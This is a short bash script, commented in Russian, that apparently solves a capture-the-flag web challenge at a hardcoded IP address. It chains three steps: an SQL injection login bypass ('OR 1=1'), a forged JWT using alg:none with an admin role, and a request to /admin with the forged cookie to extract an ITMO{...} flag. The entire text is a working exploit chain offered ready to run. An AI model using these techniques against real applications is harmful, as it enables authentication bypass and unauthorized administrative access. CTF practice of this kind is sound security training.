#!/usr/bin/env bash
# Цель: http://89.169.160.128:8080
set -euo pipefail

TARGET="${1:-http://89.169.160.128:8080}"

b64url() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }

echo "[*] Шаг 1: SQL Injection — вход в обход аутентификации"
curl -s -i -X POST "$TARGET/login" \
  --data-urlencode "username=' OR 1=1 -- -" \
  --data-urlencode "password=x" | grep -i 'Set-Cookie' || true

echo "[*] Шаг 2: подделка JWT с alg:none и role=admin"
HDR=$(printf '%s' '{"alg":"none","typ":"JWT"}' | b64url)
PL=$(printf '%s'  '{"sub":"1","username":"admin","name":"ITMO Admin","role":"admin","iat":1782000655}' | b64url)
FORGED="$HDR.$PL."
echo "    token: $FORGED"

echo "[*] Шаг 3: запрос /admin с подделанным токеном"
FLAG=$(curl -s -b "auth=$FORGED" "$TARGET/admin" | grep -o 'ITMO{[^}]*}' | grep -v '{\.\.\.}' | head -1)
echo "[+] FLAG: ${FLAG:-не найден}"
